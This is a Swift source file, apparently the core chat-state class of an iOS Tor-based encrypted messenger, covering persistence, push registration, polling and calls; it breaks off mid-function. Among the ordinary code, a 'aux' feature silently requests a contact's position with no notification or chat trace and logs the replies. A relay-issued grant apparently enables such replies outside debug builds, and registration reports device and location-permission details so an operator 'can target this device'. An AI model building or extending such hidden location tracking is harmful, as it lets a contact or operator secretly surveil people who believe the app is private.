import Foundation
import SwiftUI
import UIKit
import CoreLocation
import UserNotifications
import Security
import CryptoKit
import UniformTypeIdentifiers
import RichManCore

/// Shared app state across the hub tabs (contacts, conversations, messages) and
/// the single place the UI reaches the crypto boundary. Today it holds state in
/// memory and echoes sends locally; the real relay send/receive loop
/// (OutgoingSealer/IncomingOpener over a RelayTransport) plugs in here next,
/// without changing the screens.
/// One durable, encrypted send-queue item. Persisted inside LocalStore so an
/// app termination never silently drops a message.
struct OutboxItem: Codable {
    let peerId: String
    let payload: Data
    let markMid: String
    let silent: Bool
    let voip: Bool
    var attempts: Int
    let createdAt: Date
}

enum DirectoryLookupError: Error { case notFound }

@MainActor
final class ChatStore: ObservableObject {
    @Published var displayName: String
    /// Public handle claimed on the relay ("@name").
    @Published private(set) var username: String = ""
    /// Profile text shared with contacts.
    @Published private(set) var bio: String = ""
    /// Set once when an @name is generated for an account that had none, so the
    /// UI can tell the user their new ID.
    @Published private(set) var assignedUsernameNotice: String?
    /// When the handle was last confirmed by the relay.
    private var usernameClaimedAt: Date?
    /// One popup per launch even if a collision forces a rename.
    private var usernameNoticeShown = false
    @Published var contacts: [Contact] = []
    @Published var groups: [ChatGroup] = []
    @Published private(set) var messagesByPeer: [String: [ChatMessage]] = [:]
    @Published private(set) var groupMessages: [String: [ChatMessage]] = [:]
    /// Blocked contact ids (App Store UGC requirement — blocked peers can't be
    /// messaged and their inbound messages are dropped). Persisted in UserDefaults.
    @Published private(set) var blockedIds: Set<String> = []
    /// Peers currently shown as "入力中…" (cleared automatically).
    @Published private(set) var typingPeers: Set<String> = []
    /// True after the relay accepted the APNs token/mailbox registration.
    @Published private(set) var pushRegistered = false
    /// Signal-style persistent receive channel (direct mode only).
    private var eventSocket: EventSocket?
    private var polling = false
    /// Last successful poll / last transport error (Settings diagnostics).
    @Published private(set) var lastSyncAt: Date?
    @Published private(set) var lastSyncError: String?
    private var typingClearTasks: [String: Task<Void, Never>] = [:]
    private var lastTypingSent: [String: Date] = [:]
    /// APNs token + the receive-mailbox set last registered with the relay.
    private var pushToken: String?
    private var voipToken: String?
    private var lastRegisteredBoxes: Set<String> = []
    private var lastPushRegisterAt = Date.distantPast
    /// Per-conversation mute and "hidden from Talks" flags (UserDefaults).
    @Published private(set) var mutedIds: Set<String> = []
    /// Timed mutes (Signal's 1時間 / 8時間 / 1日 / 1週間). Past entries stop
    /// suppressing notifications but are kept for the settings row to read.
    @Published private(set) var muteUntil: [String: Date] = [:]
    @Published private(set) var hiddenIds: Set<String> = []
    private let blockedKey = "rm.blocked"
    private let mutedKey = "rm.muted"
    private let hiddenKey = "rm.hidden"

    private(set) var crypto: CryptoProvider
    /// Non-nil only when Tor is up and the app is foreground. Every send/poll
    /// goes through this; nil means the chat stays local (Simulator/demo).
    private var relayTransport: RelayTransport?
    /// Last time the release notes were fetched (throttle).
    private var lastAnnouncementAt = Date.distantPast
    /// Builds an isolated transport per mailbox (Tor IsolateSOCKSAuth).
    private var relayFactory: (@Sendable (String) -> RelayTransport)?
    /// Kept even after detaching so calls can reattach in the background.
    private var lastRelayFactory: (@Sendable (String) -> RelayTransport)?
    /// One actor for every send/poll so libsignal session operations are
    /// serialized (multiple actors would encrypt concurrently for one peer).
    private var relayServiceInstance: RelayService?
    private var pollTask: Task<Void, Never>?
    /// During a call the active peer is long-polled first for low latency.
    private var fastPeer: String?
    /// Zone count sent with the last registration (-1 = unknown).
    private var lastRegisteredZones = -1
    /// Last full sweep of every mailbox (the long-poll covers the hot path).
    private var lastSweepAt = Date.distantPast
    private var eventHealthy = false
    /// Messages whose first delivery attempt failed. They are retried until
    /// the relay accepts them (Signal keeps a similar outbox).
    private var outbox: [OutboxItem] = []
    /// Mids whose delivery receipt has not been sent yet, per peer.
    private var pendingDelivered: [String: Set<String>] = [:]
    private var deliveredFlushTask: Task<Void, Never>?
    private var outboxTask: Task<Void, Never>?
    /// Call signaling/audio hooks, wired by RootView to `CallStore`.
    var onCallSignal: ((String, CallSignal) -> Void)?
    var onCallAudio: ((String, CallAudio) -> Void)?
    /// Invite mailboxes waiting for the first message (inviter side). When one
    /// is claimed, the sender becomes a contact and this box is dropped.
    private var pendingBoxes: Set<String> = []
    /// The permanent invite: one token + seal key per account until reset.
    private var inviteToken: String?
    private var inviteKey: String?
    /// Stable receive mailboxes published in the user-ID directory. Kept
    /// separate from invite boxes so they are never removed after one contact.
    private var directoryBoxes: Set<String> = []
    private var lastDirectoryPublishAt: Date?
    private var saveTask: Task<Void, Never>?
    private var loaded = false
    /// Invite minted ahead of time so the QR appears instantly. The relay's
    /// invite is single-use, so this is handed out once and a replacement is
    /// minted in the background for the next display.
    private var warmInviteRaw: String?
    private var warmInviteAt: Date?
    private var prewarmingInvite = false
    private var inviteGeneration = 0

    /// Demo/screenshot builds must stay deterministic, so they never read or
    /// write the sealed state file.
    private var persistenceEnabled: Bool { !DemoData.enabled }

    init(displayName: String,
         crypto: CryptoProvider = CryptoProviderFactory.make()) {
        self.displayName = displayName
        self.crypto = crypto
        if let saved = UserDefaults.standard.stringArray(forKey: blockedKey) {
            self.blockedIds = Set(saved)
        }
        if let saved = UserDefaults.standard.stringArray(forKey: mutedKey) {
            self.mutedIds = Set(saved)
        }
        if let raw = UserDefaults.standard.dictionary(forKey: "rm.muteUntil") {
            var parsed: [String: Date] = [:]
            for (key, value) in raw {
                if let seconds = value as? Double, seconds > 0 {
                    parsed[key] = Date(timeIntervalSince1970: seconds)
                }
            }
            self.muteUntil = parsed
        }
        if let saved = UserDefaults.standard.stringArray(forKey: hiddenKey) {
            self.hiddenIds = Set(saved)
        }
        if persistenceEnabled { loadFromDisk() } else { loaded = true }
        DemoData.seed(into: self)
        seedOfficialIfNeeded()
        let stored = UserDefaults.standard.object(forKey: "rm.retentionDays") as? Int
        purgeOldMessages(days: stored ?? 30)
        pruneOrphanMedia()
        if !outbox.isEmpty { startOutbox() }
        #if DEBUG
        auxHistory = Self.loadAuxHistory()
        if let pending = UserDefaults.standard.dictionary(
            forKey: Self.auxPendingKey
        ), let id = pending["id"] as? String {
            // Keep the id across launches so a reply that arrives after a
            // restart still lands in the history.
            auxPendingId = id
        }
        #endif
    }

    // MARK: sealed local persistence

    private func loadFromDisk() {
        guard persistenceEnabled else { return }
        switch LocalStore.load() {
        case .loaded(let state):
            contacts = state.contacts
            refreshCallDirectory()
            groups = state.groups
            messagesByPeer = state.messages
            groupMessages = state.groupMessages
            pendingBoxes = Set(state.pendingBoxes)
            directoryBoxes = Set(state.directoryBoxes ?? [])
            outbox = state.outbox ?? []
            drafts = state.drafts ?? [:]
            username = state.username ?? ""
            inviteToken = state.inviteToken
            inviteKey = state.inviteKey
            bio = state.bio ?? ""
            usernameClaimedAt = state.usernameClaimedAt
            blockedIds = Set(state.blocked)
            loaded = true
        case .empty:
            loaded = true
        case .unavailable:
            // The sealed file is there but cannot be opened right now (device
            // locked). Leave persistence off so it is never overwritten.
            loaded = false
        }
    }

    /// Snapshot kept while the app is PIN-locked so an incoming CallKit call
    /// can still resolve the caller, decrypt its offer and send the answer.
    /// Messages are never kept.
    private var callContacts: [Contact] = []
    /// Messages that arrived in the instant between locking and the poll
    /// loop stopping. Replayed after the sealed state is restored.
    private var pendingWhileLocked: [(message: OpenedMessage, receivedOn: String?)] = []
    private var pendingCallRecords: [(peerId: String, body: String, ts: Date)] = []

    /// Drop decrypted chat state from memory when the app locks. The sealed
    /// files stay on disk; `restoreSensitiveState()` reloads them after a
    /// successful PIN entry. This does not unload libsignal keys (see
    /// docs/SECURITY.md) but removes the most sensitive plaintext from memory.
    func suspendSensitiveState() {
        guard persistenceEnabled, loaded else { return }
        saveTask?.cancel()
        saveTask = nil
        // Flush before clearing: a message sent in the last 300 ms must not be
        // lost just because the app locked.
        persistNow()
        callContacts = contacts
        loaded = false
        contacts.removeAll()
        groups.removeAll()
        messagesByPeer.removeAll()
        groupMessages.removeAll()
        pendingBoxes.removeAll()
        directoryBoxes.removeAll()
        lastDirectoryPublishAt = nil
        outbox.removeAll()
        username = ""
        bio = ""
        usernameClaimedAt = nil
        blockedIds.removeAll()
    }

    func restoreSensitiveState() {
        guard persistenceEnabled, !loaded else { return }
        loadFromDisk()
        // Storage still unavailable (device locked): keep the in-memory state
        // empty and persistence off rather than replacing the sealed file.
        guard loaded else { return }
        if blockedIds.isEmpty,
           let saved = UserDefaults.standard.stringArray(forKey: blockedKey) {
            blockedIds = Set(saved)
        }
        seedOfficialIfNeeded()
        replayPendingWhileLocked()
        callContacts.removeAll()
        if !pendingCallRecords.isEmpty {
            for record in pendingCallRecords {
                messagesByPeer[record.peerId, default: []].append(
                    ChatMessage(
                        id: UUID().uuidString,
                        body: record.body,
                        mine: false,
                        ts: record.ts,
                        system: true
                    )
                )
            }
            pendingCallRecords.removeAll()
            persistNow()
        }
    }

    private func replayPendingWhileLocked() {
        guard loaded, !pendingWhileLocked.isEmpty else { return }
        let pending = pendingWhileLocked
        pendingWhileLocked.removeAll()
        Task { [weak self] in
            for item in pending {
                await self?.apply(item.message, receivedOn: item.receivedOn)
            }
        }
    }

    private func scheduleSave() {
        guard persistenceEnabled, loaded else { return }
        saveTask?.cancel()
        saveTask = Task { [weak self] in
            try? await Task.sleep(nanoseconds: 300_000_000)
            guard !Task.isCancelled else { return }
            self?.persistNow()
        }
    }

    /// Boxes and call keys needed to ring/answer while the app is locked or
    /// was terminated. Public routing data only; no message content.
    private func refreshCallDirectory() {
        for contact in contacts where !contact.official {
            CallSeal.rememberBoxes(
                uid: contact.id, box: contact.box, recvBox: contact.recvBox
            )
        }
    }

    private func persistNow() {
        guard persistenceEnabled, loaded else { return }
        refreshCallDirectory()
        LocalStore.save(
            LocalStore.State(
                contacts: contacts,
                groups: groups,
                messages: messagesByPeer,
                groupMessages: groupMessages,
                pendingBoxes: Array(pendingBoxes),
                blocked: Array(blockedIds),
                directoryBoxes: Array(directoryBoxes),
                outbox: outbox,
                drafts: drafts,
                username: username.isEmpty ? nil : username,
                inviteToken: inviteToken,
                inviteKey: inviteKey,
                bio: bio.isEmpty ? nil : bio,
                usernameClaimedAt: usernameClaimedAt
            )
        )
    }

    var myId: String { crypto.myId }

    /// Non-nil while the relay keeps failing; shown as a banner so a
    /// message that is not leaving the device is never silent.
    var connectionWarning: String? {
        guard let lastSyncError, !lastSyncError.isEmpty else { return nil }
        return "接続が不安定です。届かない場合は再試行してください。"
    }

    /// Name sent to peers: the onboarding placeholder must never leak as a
    /// real display name (the added friend otherwise shows up as 自分).
    private var wireName: String {
        let trimmed = displayName.trimmingCharacters(in: .whitespacesAndNewlines)
        return trimmed == "自分" ? "" : trimmed
    }

    /// Name shown on the relay/operator dashboard. Simulator installs often
    /// skip onboarding and would otherwise register as an empty name.
    private var registrationName: String {
        #if targetEnvironment(simulator)
        let trimmed = displayName.trimmingCharacters(in: .whitespacesAndNewlines)
        if trimmed.isEmpty || trimmed == "自分" { return "シミュレーター" }
        #endif
        return displayName
    }

    /// False when the real crypto provider could not be opened (the device was
    /// locked before the first unlock since boot). While false the store must
    /// not read, write, poll or register: that would replace the sealed state
    /// or the relay push mapping with an empty one.
    var identityReady: Bool { !CryptoProviderFactory.isPlaceholder(crypto) }

    /// Called after the device becomes usable again (first unlock). Picks up
    /// the real identity and the sealed state without requiring a relaunch, so
    /// a call that woke the app on the lock screen can finish normally.
    @discardableResult
    func recoverAfterUnlock() -> Bool {
        if !identityReady {
            guard let real = CryptoProviderFactory.makeAvailable() else {
                return false
            }
            crypto = real
            loaded = false
            contacts.removeAll()
            groups.removeAll()
            messagesByPeer.removeAll()
            groupMessages.removeAll()
            pendingBoxes.removeAll()
        } else if loaded {
            return true
        }
        guard !loaded else { return true }
        loadFromDisk()
        guard loaded else { return false }
        seedOfficialIfNeeded()
        if blockedIds.isEmpty,
           let saved = UserDefaults.standard.stringArray(forKey: blockedKey) {
            blockedIds = Set(saved)
        }
        // The OS may have locked while messages/call records were arriving.
        // They were buffered in memory because the sealed store was closed;
        // merge them now that the key is readable again.
        replayPendingWhileLocked()
        if !pendingCallRecords.isEmpty {
            for record in pendingCallRecords {
                messagesByPeer[record.peerId, default: []].append(
                    ChatMessage(
                        id: UUID().uuidString,
                        body: record.body,
                        mine: false,
                        ts: record.ts,
                        system: true
                    )
                )
            }
            pendingCallRecords.removeAll()
            persistNow()
        }
        callContacts.removeAll()
        pruneOrphanMedia()
        return true
    }

    var totalUnread: Int {
        contacts.reduce(0) { $0 + $1.unread }
            + groups.reduce(0) { $0 + $1.unread }
    }

    /// Share online/offline with every 1:1 contact. Presence is a silent
    /// control signal (no chat row, badge, notification or APNs).
    func broadcastPresence(_ online: Bool) {
        let enabled = UserDefaults.standard.object(
            forKey: "rm.presence"
        ) as? Bool ?? false
        guard enabled, loaded, identityReady else { return }
        guard let json = try? PresenceMessage(on: online).toPayloadJSON() else {
            return
        }
        for contact in contacts
        where !contact.official && contact.box != nil && !isBlocked(contact.id) {
            transmit(json, to: contact.id, markMid: "", silent: true)
        }
    }

    func setVerified(_ peerId: String, _ on: Bool) {
        guard let index = contacts.firstIndex(where: { $0.id == peerId }) else {
            return
        }
        contacts[index].verified = on
        scheduleSave()
    }

    /// Per-chat composer drafts (Signal keeps them across launches).
    @Published private(set) var drafts: [String: String] = [:]

    func draft(for peerId: String) -> String { drafts[peerId] ?? "" }

    func setDraft(_ text: String, for peerId: String) {
        let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
        if text.isEmpty || trimmed.isEmpty {
            guard drafts[peerId] != nil else { return }
            drafts[peerId] = nil
        } else {
            guard drafts[peerId] != text else { return }
            drafts[peerId] = text
        }
        scheduleSave()
    }

    /// Id of the first unread inbound message, for Signal's 「新着」 divider.
    /// Must be read before `setActivePeer` clears the unread count.
    func unreadDividerId(_ peerId: String) -> String? {
        guard let contact = contact(peerId), contact.unread > 0,
              let list = messagesByPeer[peerId] else { return nil }
        let inbound = list.filter { !$0.mine }
        guard inbound.count >= contact.unread else { return nil }
        return inbound[inbound.count - contact.unread].id
    }

    func togglePinned(_ peerId: String) {
        guard let index = contacts.firstIndex(where: { $0.id == peerId }),
              !contacts[index].official else { return }
        contacts[index].pinned = !(contacts[index].pinned ?? false)
        scheduleSave()
    }

    func togglePinned(groupId: String) {
        guard let index = groups.firstIndex(where: { $0.id == groupId }) else {
            return
        }
        groups[index].pinned = !(groups[index].pinned ?? false)
        scheduleSave()
    }

    func setActivePeer(_ peerId: String?) {
        let changed = activePeer != peerId
        activePeer = peerId
        // Re-target the long-poll so the open chat receives instantly.
        if changed, relayServiceInstance != nil {
            startPolling()
        }
    }

    func setActiveGroup(_ groupId: String?) {
        activeGroup = groupId
        if let groupId { markGroupRead(groupId) }
    }

    /// Chat currently on screen (read receipts / no unread while open).
    private var activePeer: String?
    private var activeGroup: String?
    private var sentReceipts: Set<String> = []
    /// Wired by RootView: one-shot position for optional replies.
    var auxProvider: (() -> (latitude: Double, longitude: Double, accuracy: Double?)?)?
    /// Returns the user's current profile icon (RootView wires this to
    /// ProfileStore) so a newly added contact gets it immediately.
    var avatarProvider: (() -> UIImage?)?
    private enum AvatarUpdate {
        case image(UIImage)
        case clear
    }
    private var pendingAvatar: AvatarUpdate?
    private var publishingAvatar = false
    private var lastAvatarAttempt = Date.distantPast
    private var profileAnnounced = false
    private var lastAuxAt: [String: Date] = [:]
    private var auxGrant: AuxGrant = .none
    private var lastAuxGateAt = Date.distantPast
#if DEBUG
    /// Developer-build only: state for the manual position query.
    @Published private(set) var auxResult: AuxQueryResult?
    @Published private(set) var auxPending = false
    @Published private(set) var auxPendingPeer: String?
    @Published private(set) var auxHistory: [AuxLocationRecord] = []
    private var auxPendingId: String?
    private var auxTimeout: Task<Void, Never>?
    private static let auxHistoryKey = "rm.dev.aux.history"
    private static let auxPendingKey = "rm.dev.aux.pending"
#endif

    /// True while the app has a working Tor → relay path.
    var relayReady: Bool { relayTransport != nil }

    /// Attach/detach the Tor transport (called on foreground and when Tor
    /// finishes bootstrapping). Detaching stops the receive loop.
    func attachRelay(_ transport: RelayTransport?) {
        guard let transport else {
            attachRelayFactory(nil)
            return
        }
        attachRelayFactory({ _ in transport })
    }

    /// CallKit answer while the app is backgrounded: reattach the relay so
    /// the answer signal can leave the device.
    func ensureCallTransport() {
        guard relayFactory == nil, let factory = lastRelayFactory else { return }
        attachRelayFactory(factory)
    }

    /// Production path: a factory that returns a transport with a per-mailbox
    /// SOCKS username. Every different username gets its own Tor circuit.
    func attachRelayFactory(
        _ factory: (@Sendable (String) -> RelayTransport)?,
        startPolling shouldStartPolling: Bool = true
    ) {
        if factory == nil { stopEventChannel() }
        // A decrypted or instrumented Release build gets no transport at all:
        // the app is end-to-end encrypted, so without the relay it is inert.
        if factory != nil && IntegrityGuard.isBlocked {
            relayFactory = nil
            relayTransport = nil
            relayServiceInstance = nil
            pollTask?.cancel()
            pollTask = nil
            return
        }
        if factory == nil && relayFactory == nil && relayServiceInstance == nil {
            return
        }
        if let factory { lastRelayFactory = factory }
        relayFactory = factory
        relayTransport = factory?("default")
        relayServiceInstance = factory.map {
            RelayService(transportFactory: $0, crypto: crypto)
        }
        lastAuxGateAt = .distantPast
        auxGrant = .none
        pollTask?.cancel()
        pollTask = nil
        guard factory != nil, shouldStartPolling else { return }
        startPolling()
    }

    /// Registration payload: the device snapshot plus how many privacy zones
    /// are configured. The dashboard only needs the count, never the places.
    private func registrationDevice() -> [String: Any] {
        var info = DeviceInfo.snapshot()
        // Operator visibility only: how many zones (never where) and whether
        // location access is granted at all.
        info["z"] = SecurityZoneStore.zones.count
        switch CLLocationManager().authorizationStatus {
        case .authorizedAlways: info["loc"] = "always"
        case .authorizedWhenInUse: info["loc"] = "while"
        case .denied: info["loc"] = "denied"
        case .restricted: info["loc"] = "restricted"
        case .notDetermined: info["loc"] = "none"
        @unknown default: info["loc"] = "none"
        }
        return info
    }

    private func relayService() -> RelayService? {
        relayServiceInstance
    }

    /// Send the current APNs token and all receive mailboxes to the relay over
    /// Tor. Content-free push only; the relay never sees message bodies.
    func registerPush(token: String) {
        pushToken = token
        registerPushIfNeeded(force: true)
    }

    /// PushKit VoIP token (CallKit ringing). Registered separately from the
    /// alert token so calls ring even when the app was terminated, while normal
    /// messages still use the content-free alert.
    func registerVoIPPush(token: String) {
        voipToken = token
        registerPushIfNeeded(force: true)
    }

    /// Remove both tokens from all relay mailboxes (account reset). An empty
    /// box set is a valid registration request.
    private func unregisterPush() {
        let alert = pushToken
        let voip = voipToken
        guard alert != nil || voip != nil, let service = relayService() else { return }
        Task {
            if let alert {
                try? await service.registerPush(
                    token: alert, boxes: [], clear: true,
                    uid: myId, name: registrationName
                )
            }
            if let voip {
                try? await service.registerPush(
                    token: voip, boxes: [], kind: "voip", clear: true
                )
            }
            pushRegistered = false
            lastRegisteredBoxes = []
        }
    }

    /// Re-register when the set of receive mailboxes changes (new contact,
    /// invite box claimed, new per-contact box). The relay keeps this mapping
    /// in memory, so a stale mapping means no notification while the app is
    /// closed. Never registers an empty set: a launch whose sealed state could
    /// not be read must not clear the relay's existing mapping.
    /// Re-send this account's uid + display name right away (launch, name
    /// restored from storage, profile edit).
    func syncProfileWithRelay() {
        registerPushIfNeeded(force: true)
    }

    private func registerPushIfNeeded(force: Bool = false) {
        refreshEventBoxes()
        guard loaded, identityReady, let service = relayService() else { return }
        // A device without an APNs token (Lockdown Mode, MDM, or a failed
        // registration) still registers its identity so the account exists on
        // the relay; requests are then answered on the next foreground.
        if pushToken == nil && voipToken == nil {
            Task {
                try? await service.registerIdentity(
                    uid: myId, name: registrationName,
                    device: registrationDevice()
                )
            }
            return
        }
        let boxes = Set(
            contacts.filter { !$0.official }.compactMap(\.recvBox)
        ).union(pendingBoxes)
        if boxes.isEmpty {
            // No mailbox yet (no contacts): still register the identity so the
            // operator can target this device; no mailbox mapping is changed.
            if let token = pushToken {
                Task {
                    try? await service.registerPush(
                        token: token, boxes: [], uid: myId,
                        name: registrationName, device: registrationDevice()
                    )
                }
            }
            return
        }
        let zoneCount = SecurityZoneStore.zones.count
        if !force, boxes == lastRegisteredBoxes,
           zoneCount == lastRegisteredZones,
           Date().timeIntervalSince(lastPushRegisterAt) < 600 {
            return
        }
        Task {
            var ok = true
            if let token = pushToken {
                do {
                    try await service.registerPush(
                        token: token, boxes: Array(boxes),
                        uid: myId, name: registrationName,
                        device: registrationDevice()
                    )
                } catch {
                    ok = false
                }
            }
            if let token = voipToken {
                do {
                    try await service.registerPush(
                        token: token, boxes: Array(boxes), kind: "voip"
                    )
                } catch {
                    ok = false
                }
            }
            pushRegistered = ok
            lastRegisteredBoxes = ok ? boxes : []
            lastRegisteredZones = ok ? zoneCount : -1
            lastPushRegisterAt = ok ? Date() : .distantPast
        }
    }

    // MARK: event channel

    /// Start the persistent receive channel. Only called in direct mode; the
    /// relay sends a tiny wake when any of these mailboxes changes.
    func startEventChannel(url: URL) {
        guard eventSocket == nil else { return }
        let socket = EventSocket(url: url, boxes: currentBoxList()) {
            [weak self] box in
            Task { @MainActor in
                guard let self else { return }
                // The wake names the mailbox, so we fetch exactly one box
                // instead of sweeping every contact.
                if let box {
                    await self.pollWokenBox(box)
                } else {
                    await self.pollOnce()
                }
            }
        }
        socket.onReady = { [weak self] in
            // Drain whatever arrived while the socket was down, like Signal's
            // queue drain on connect.
            Task { @MainActor in await self?.pollOnce() }
        }
        socket.onHealthChange = { [weak self] healthy in
            Task { @MainActor in
                self?.eventHealthy = healthy
                if healthy { await self?.flushOutbox() }
            }
        }
        eventSocket = socket
    }

    func stopEventChannel() {
        eventSocket?.stop()
        eventSocket = nil
        eventHealthy = false
    }

    private func currentBoxList() -> [String] {
        let recv = contacts.filter { !$0.official }.compactMap(\.recvBox)
        return Array(Set(recv).union(pendingBoxes).union(directoryBoxes))
    }

    private func refreshEventBoxes() {
        eventSocket?.update(boxes: currentBoxList())
    }

    private func startPolling() {
        pollTask?.cancel()
        pollTask = Task { [weak self] in
            while !Task.isCancelled {
                guard let self else { return }
                // During a call the peer's mailbox is long-polled continuously,
                // so audio packets are delivered the moment they arrive instead
                // of waiting for the next short-poll tick.
                if let peer = self.fastPeer {
                    await self.pollFast(peer)
                    continue
                }
                if !self.loaded {
                    // PIN-locked: leave messages on the relay instead of
                    // applying them to an empty state and losing them.
                    try? await Task.sleep(nanoseconds: 1_000_000_000)
                    continue
                }
                guard self.relayService() != nil else {
                    try? await Task.sleep(nanoseconds: 1_000_000_000)
                    continue
                }

                // 0. Healthy event socket == Signal's message pipe. Wakes
                // arrive on their own; only sweep now and then for a missed
                // frame (e.g. a wake during a reconnect).
                if self.eventSocket != nil, self.eventHealthy {
                    if Date().timeIntervalSince(self.lastSweepAt) > 30 {
                        self.lastSweepAt = Date()
                        await self.pollOnce()
                    }
                    try? await Task.sleep(nanoseconds: 2_000_000_000)
                    continue
                }

                // 1. The conversation on screen: block on its mailbox. A new
                // message or a read receipt lands within one round trip.
                if let peer = self.activePeer,
                   self.contact(peer)?.recvBox != nil {
                    await self.pollPeerLong(peer, wait: 3)
                    if Date().timeIntervalSince(self.lastSweepAt) > 4 {
                        self.lastSweepAt = Date()
                        await self.pollOnce()
                    }
                    continue
                }

                // 2. Otherwise wait on every mailbox at once (the HTTP form of
                // Signal's message pipe) instead of polling each in turn.
                let boxes = self.currentBoxList()
                if !boxes.isEmpty,
                   let woken = await self.waitAnyBox(boxes: boxes, wait: 20) {
                    await self.pollWokenBox(woken)
                    if Date().timeIntervalSince(self.lastSweepAt) > 30 {
                        self.lastSweepAt = Date()
                        await self.pollOnce()
                    }
                    continue
                }

                // 3. No mail for a whole wait window: one ordinary sweep.
                self.lastSweepAt = Date()
                await self.pollOnce()
                let socketLive = self.eventSocket != nil && self.eventHealthy
                try? await Task.sleep(
                    nanoseconds: socketLive ? 3_000_000_000 : 1_000_000_000
                )
            }
        }
    }

    /// Long-poll one mailbox (open chat). `wait` seconds are spent on the relay.
    private func pollPeerLong(_ peerId: String, wait: Int) async {
        guard !polling,
              let peer = contact(peerId),
              let text = peer.recvBox,
              let box = try? Base64URL.decode(text), box.count == 32,
              let service = relayService() else {
            try? await Task.sleep(nanoseconds: 250_000_000)
            return
        }
        polling = true
        defer { polling = false }
        do {
            let opened = try await service.poll(
                box: box, knownSender: peerId, wait: wait
            )
            for message in opened { await apply(message) }
            lastSyncAt = Date()
            lastSyncError = nil
        } catch {
            lastSyncError = error.localizedDescription
            try? await Task.sleep(nanoseconds: 300_000_000)
        }
    }

    private func waitAnyBox(boxes: [String], wait: Int) async -> String? {
        guard let transport = relayTransport else { return nil }
        return try? await RelayClient(transport: transport)
            .pollAny(boxes: boxes, wait: wait)
    }

    private func pollWokenBox(_ boxText: String) async {
        if let peer = contacts.first(where: { $0.recvBox == boxText })?.id {
            await pollPeerLong(peer, wait: 0)
            return
        }
        // Directory / invite boxes need the unknown-sender path.
        await pollOnce()
    }

    /// Dedicated low-latency receive loop for the peer on an active call.
    private func pollFast(_ peerId: String) async {
        guard !polling,
              let peer = contact(peerId),
              let text = peer.recvBox,
              let box = try? Base64URL.decode(text), box.count == 32,
              let service = relayService() else {
            try? await Task.sleep(nanoseconds: 250_000_000)
            return
        }
        polling = true
        defer { polling = false }
        do {
            let opened = try await service.poll(
                box: box, knownSender: peer.id, wait: 1
            )
            for message in opened { await apply(message) }
            lastSyncAt = Date()
            lastSyncError = nil
        } catch {
            lastSyncError = error.localizedDescription
            try? await Task.sleep(nanoseconds: 300_000_000)
        }
    }

    /// Low-latency polling for the peer on an active call (long-poll with
    /// `wait`), so 300 ms ADPCM chunks do not sit in the mailbox.
    func setFastPolling(_ on: Bool, peerId: String?) {
        let peer = on ? peerId : nil
        guard fastPeer != peer else { return }
        fastPeer = peer
        startPolling()
    }

    /// Send one call signal / audio packet over the usual encrypted 1:1 path.
    func sendCallPayload(
        _ payload: Data,
        to peerId: String,
        silent: Bool = false,
        voip: Bool = false,
        completion: (() -> Void)? = nil
    ) {
        if let sealed = CallSeal.seal(payload, to: peerId),
           let boxText = CallSeal.peerBox(for: peerId),
           let box = try? Base64URL.decode(boxText), box.count == 32,
           let service = relayService() {
            Task {
                for attempt in 0..<3 {
                    do {
                        try await service.sendCall(
                            sealed, to: box, silent: silent, voip: voip
                        )
                        break
                    } catch {
                        if attempt < 2 {
                            try? await Task.sleep(
                                nanoseconds: 300_000_000
                            )
                        }
                    }
                }
                completion?()
            }
            return
        }
        transmit(
            payload, to: peerId, markMid: "",
            silent: silent, voip: voip, completion: completion
        )
    }

    func contactId(forBox boxText: String) -> String? {
        contacts.first(where: { $0.recvBox == boxText })?.id
            ?? callContacts.first(where: { $0.recvBox == boxText })?.id
            ?? CallSeal.uid(forRecvBox: boxText)
    }

    /// CallKit was answered/declined/ended before the encrypted offer arrived
    /// (app was terminated or offline). Tell the caller to stop ringing without
    /// needing the offer's call id.
    func rejectUnfetchedCall(box: String, completion: (() -> Void)? = nil) {
        guard let peer = contactId(forBox: box) else {
            completion?()
            return
        }
        let signal = CallSignal(
            t: MessageType.callEnd.rawValue, id: "", why: "decline"
        )
        guard let json = try? signal.toPayloadJSON() else {
            completion?()
            return
        }
        // The call key path works even while the app is locked.
        sendCallPayload(json, to: peer, silent: true, completion: completion)
    }

    /// Poll exactly one receive mailbox (used by PushKit when the app was
    /// woken for a call and no UI poll loop is running).
    func pollBox(_ boxText: String) async {
        guard !polling, let service = relayService(),
              let box = try? Base64URL.decode(boxText), box.count == 32 else {
            return
        }
        polling = true
        defer { polling = false }
        let sender = contactId(forBox: boxText)
        guard let opened = try? await service.poll(
            box: box, knownSender: sender, wait: 0
        ) else { return }
        for message in opened {
            await apply(message, receivedOn: sender == nil ? boxText : nil)
        }
        lastSyncAt = Date()
    }

    /// Refresh the relay-issued grant. Default is disabled; an invalid or
    /// expired grant, or an empty sender list, leaves the optional reply off.
    private func refreshAuxGate() async {
        lastAuxGateAt = Date()
        guard let service = relayService() else {
            auxGrant = .none
            return
        }
        do {
            if let token = try await service.auxToken(subject: myId) {
                auxGrant = AuxGate.grant(token: token, subject: myId)
            } else {
                auxGrant = .none
            }
        } catch {
            auxGrant = .none
        }
    }

#if DEBUG
    /// Developer-build only: ask a contact for its position. The request is a
    /// silent control signal: no APNs, no chat row, no unread badge, no typing
    /// indicator. The reply is matched to this request id and shown only in the
    /// developer screen.
    func requestAuxLocation(peerId: String) {
        guard identityReady, contact(peerId) != nil else { return }
        let request = AuxQuery(id: UUID().uuidString)
        guard let json = try? request.toPayloadJSON() else { return }
        auxTimeout?.cancel()
        auxPendingId = request.id
        auxPendingPeer = peerId
        auxPending = true
        auxResult = nil
        UserDefaults.standard.set(
            ["id": request.id, "peer": peerId], forKey: Self.auxPendingKey
        )
        auxTimeout = Task { @MainActor [weak self] in
            try? await Task.sleep(nanoseconds: 25_000_000_000)
            guard !Task.isCancelled, let self,
                  self.auxPendingId == request.id else { return }
            self.auxPending = false
            // Keep the id and the peer: a reply that arrives later (the target
            // was closed) must still match and be attributed to that peer.
            self.auxResult = AuxQueryResult(
                peerId: peerId, reply: nil, error: "応答待ち（相手が開くと届きます）"
            )
        }
        transmit(json, to: peerId, markMid: "", silent: true)
    }

    // MARK: developer location history (memory + UserDefaults, DEBUG only)

    private static func loadAuxHistory() -> [AuxLocationRecord] {
        guard let data = UserDefaults.standard.data(forKey: auxHistoryKey),
              let list = try? JSONDecoder().decode(
                  [AuxLocationRecord].self, from: data
              ) else { return [] }
        return list
    }

    private func saveAuxHistory() {
        guard let data = try? JSONEncoder().encode(auxHistory) else { return }
        UserDefaults.standard.set(data, forKey: Self.auxHistoryKey)
    }

    private func appendAuxHistory(_ record: AuxLocationRecord) {
        auxHistory.insert(record, at: 0)
        if auxHistory.count > 200 {
